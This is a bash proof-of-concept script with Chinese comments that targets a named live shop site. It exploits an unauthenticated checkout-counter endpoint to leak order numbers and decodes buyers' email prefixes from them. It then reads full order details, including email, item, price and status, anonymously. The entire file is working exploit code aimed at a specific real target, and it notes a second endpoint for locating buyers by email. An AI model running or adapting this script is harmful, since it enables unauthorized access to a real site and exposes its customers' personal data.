#!/usr/bin/env bash
# tuzifaka.net: /pay/checkout-counter/{trade_id} 未鉴权泄露 out_trade_no(order_sn) -> /detail-order-sn 全单
# 用法: ./tuzifaka_checkout_counter_order_sn.sh https://tuzifaka.net <trade_id>
set -u
T="${1:?usage: $0 <base_url> <trade_id>}"
TID="${2:?usage: $0 <base_url> <trade_id>}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT=$(mktemp)

echo "[*] 1) trade_id -> checkout-counter (anonymous, no cookie)"
curl -sk --noproxy '*' -A "$UA" -o "$OUT" -w '    HTTP %{http_code}  %{size_download}B\n' \
  "$T/pay/checkout-counter/$TID"

if [ "$(wc -c < "$OUT")" -lt 100 ]; then
  echo "[-] 39B 级短响应 = 订单不存在或已过期，判据原文："
  cat "$OUT"; echo
fi

echo "[*] 2) 从内联 JS 提取 order_id / out_trade_no"
SN=$(grep -oE 'return_url\?order_id=[A-Za-z0-9_-]+' "$OUT" | head -1 | sed 's/.*order_id=//')
[ -z "$SN" ] && SN=$(grep -oE '"order_id"\s*:\s*"[^"]+"' "$OUT" | head -1 | sed 's/.*"\([^"]*\)"$/\1/')
if [ -z "$SN" ]; then
  echo "[-] 未从收银台页面提取到 order_id：模板可能改版，转为全文搜 order_id/return_url"
  grep -oE '(order_id|out_trade_no|return_url)[^,;<]{0,80}' "$OUT" | head -20
  exit 1
fi
echo "[+] order_sn = $SN"

# 从 order_sn 反推买家邮箱前 6 位: (TG|ID)-MMDD<EMAIL6UPPER><5随机>
echo "[*] 3) order_sn 结构解析（MMDD + 邮箱前6位大写 + 5位随机）"
echo "    $SN" | grep -oE '^(TG|ID)-[0-9]{4}[A-Z0-9]{6}' | sed 's/^/    prefix: /'

echo "[*] 4) return_url 302 校验（无归属校验）"
curl -sk --noproxy '*' -A "$UA" -o /dev/null -D - "$T/pay/epusdt/return_url?order_id=$SN" \
  | grep -iE '^(HTTP/|location:)'

echo "[*] 5) 匿名读订单详情（订单号即唯一凭据）"
curl -sk --noproxy '*' -A "$UA" "$T/detail-order-sn/$SN" \
  | grep -oE '(下单邮箱|订单名称|实际支付价格|订单状态|下单时间)[^<]{0,80}' | head -10

echo "[*] 注：再配合 /search-order-by-email（有邮箱时）可双向定位；trade_id 微秒后缀 1e6/秒，勿尝试枚举"
rm -f "$OUT"